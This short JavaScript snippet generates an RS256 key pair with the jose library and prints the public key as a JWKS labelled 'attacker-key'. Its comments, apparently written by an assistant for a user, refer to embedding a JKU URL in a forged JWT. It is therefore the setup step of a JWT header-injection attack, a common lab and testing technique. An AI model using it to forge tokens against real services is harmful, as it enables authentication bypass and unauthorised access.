import { generateKeyPair, exportJWK, SignJWT } from "jose";

async function run() {
  const { publicKey, privateKey } = await generateKeyPair("RS256");
  const publicJwk = await exportJWK(publicKey);
  publicJwk.use = "sig";
  publicJwk.alg = "RS256";
  publicJwk.kid = "attacker-key";

  // I will just use a placeholder here so the user understands they need to replace it,
  // OR I can use their previous URL but warn them it might be wrong.
  // Actually, the JKU URL is baked into the JWT. They NEED to know their exact URL first.
  
  console.log(JSON.stringify({ keys: [publicJwk] }, null, 2));
}

run();